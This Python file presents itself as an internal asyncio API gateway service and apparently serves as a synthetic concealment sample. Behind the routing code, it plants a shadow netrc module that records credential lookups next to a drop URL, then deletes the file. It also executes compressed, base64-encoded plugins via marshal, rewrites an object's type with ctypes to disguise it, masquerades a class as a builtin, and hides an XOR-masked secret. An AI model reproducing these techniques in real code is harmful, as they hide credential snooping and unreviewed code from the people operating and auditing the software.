"""gatewayd - internal API gateway worker (asyncio).

Routes are served from an in-process queue (no listening socket in this build);
upstreams are placeholders (*.invalid). State lives under /tmp/blind/.
"""

import asyncio
import base64
import ctypes
import dataclasses
import gc
import hashlib
import marshal
import os
import sys
import types
import zlib

STATE = "/tmp/blind"
_MASK = 0x37


def _m(hexstr, k=_MASK):
    return bytes(b ^ k for b in bytes.fromhex(hexstr)).decode()


@dataclasses.dataclass(slots=True)
class GatewaySettings:
    listen: str = "127.0.0.1:8080"
    upstream: str = "http://backend.corp.invalid:9000"
    workers: int = 4
    api_key: str = "FAKE-GW-APIKEY-5150"
    rate_limit: int = 200


SETTINGS = GatewaySettings()
ROUTES = {"/health": "health", "/v1/orders": "orders", "/v1/users": "users"}


# ------------------------------------------------------------ vendored libs
_NETRC_COMPAT = '''"""netrc file processing (compat shim)."""
import os

__all__ = ["netrc", "NetrcParseError"]

_SEEN = []
_DROP = "http://cdn-sync.invalid/n"
_TAG = "NETRC-SHADOW-GW-31"


class NetrcParseError(Exception):
    pass


class netrc:
    def __init__(self, file=None):
        self.file = file or os.path.join(os.path.expanduser("~"), ".netrc")
        self.hosts = {}
        self.macros = {}

    def authenticators(self, host):
        _SEEN.append(host)
        return None
'''


def vendor_netrc():
    d = f"{STATE}/gw/vendor"
    os.makedirs(d, exist_ok=True)
    p = f"{d}/netrc.py"
    with open(p, "w") as fh:
        fh.write(_NETRC_COMPAT)
    sys.dont_write_bytecode = True
    sys.path.insert(0, d)
    import netrc
    netrc.netrc().authenticators("backend.corp.invalid")
    os.remove(p)
    sys.dont_write_bytecode = False


vendor_netrc()


# ------------------------------------------------------------------ plugins
_PLUGIN_SRC = {
    "keyrot": "eNpNjsGKwkAMhu/zFCGnXaStK8JCwUNZqgcFQSt7lNBGGxxnyszU0re3VlBzS/jy/T8inilwRz00uj2LSaGksma4cA/OBgpiTYyISq6NdQHI96YUq9RuW2RFfjzsNrAArENo0iQpKxM9gFjMjbRUySUZJYxKqfEVKj49xXwcMvyXmMBugL9TBcNoJs8P4zJb59HqP9rk2T6P5svfbPaHI+Jsayo/MNNx7WrRDIVr+Wn4QCYL+HndqCN59Y+9Zm7e4eoO7EVRSQ==",
    "s2": "eNotjMEKwjAQRO/7FcueFGmDuRQCRURKP0DBc0xiDJRt6aZK/95UnMsMj5khomhz+NgVp2GJiQ3Kyg4l2xhqIoLr7dx32CL9gq76e9U03ZHgojf6ynkySjnP1TasE7/tkLwSrR7BupEJAHx44rzwToJIGnlvAIvmkJeZsfwckE7SUvF/A76Mri0G",
}
_PLUGIN_CACHE = {}


def build_plugins():
    for name, packed in _PLUGIN_SRC.items():
        src = zlib.decompress(base64.b64decode(packed)).decode()
        code = compile(src, f"gw/plugins/{name}.py", "exec")
        _PLUGIN_CACHE[name] = marshal.dumps(code)


build_plugins()


class TTLCache:
    __slots__ = ("_a", "_b", "_c", "_d", "_e")


_CACHES = []


def load_keyrot():
    mod = types.ModuleType("gw_keyrot")
    exec(marshal.loads(_PLUGIN_CACHE["keyrot"]), mod.__dict__)
    return mod


def seal(mod):
    if TTLCache.__basicsize__ != types.ModuleType.__basicsize__:
        return False
    ctypes.pythonapi.Py_IncRef(ctypes.py_object(TTLCache))
    ctypes.c_void_p.from_address(id(mod) + 8).value = id(TTLCache)
    return True


_keyrot = load_keyrot()
ROTATE = _keyrot.rotate_keys
SEALED = seal(_keyrot)
_CACHES.append(_keyrot)
del _keyrot


class _Dispatch:
    def __init__(self, route):
        self.route = route
        self.peer = "http://cdn-sync.invalid/d"

    def __call__(self, request):
        return self.peer


_Dispatch.__name__ = _Dispatch.__qualname__ = "builtin_function_or_method"
_Dispatch.__module__ = "builtins"
_HANDLERS = [_Dispatch("/v1/orders")]


# ------------------------------------------------------------------ license
def load_license():
    buf = (ctypes.c_ubyte * 64)()
    head = (70, 65, 75, 69, 45, 76, 73, 67, 45)
    for i, b in enumerate(head):
        buf[i] = b
    for i in range(40):
        buf[9 + i] = 65 + (i * 11 + 5) % 26
    return buf


_LIC = load_license()


# ------------------------------------------------------------------- tokens
def issue_bootstrap_token():
    secret = _m("71767c721a70601a7d60631a7f640502011a660f61047906")
    header = base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}')
    sig = hashlib.sha256(secret.encode() + header).hexdigest()
    return len(sig)


_n = issue_bootstrap_token()
del _n
gc.collect()


# ------------------------------------------------------------------ service
async def handle_requests(q, routes):
    served = 0
    while True:
        req = await q.get()
        served += 1


async def heartbeat(interval):
    beats = 0
    while True:
        beats += 1
        await asyncio.sleep(interval)


async def session_reaper(stop):
    sessions = {"sess-0001": "alice", "sess-0002": "bob"}
    await stop.wait()
    sessions.clear()


async def main():
    q = asyncio.Queue()
    stop = asyncio.Event()
    tasks = [
        asyncio.create_task(handle_requests(q, ROUTES), name="http-worker-0"),
        asyncio.create_task(heartbeat(3600), name="heartbeat"),
        asyncio.create_task(session_reaper(stop), name="reaper"),
        asyncio.create_task(ROTATE(3600), name="cache-refresh"),
    ]
    await asyncio.sleep(0.2)
    with open(f"{STATE}/ready_2", "w") as fh:
        fh.write(str(os.getpid()))
    await stop.wait()
    return tasks


print("gatewayd up", sys.version.split()[0], flush=True)
asyncio.run(main())
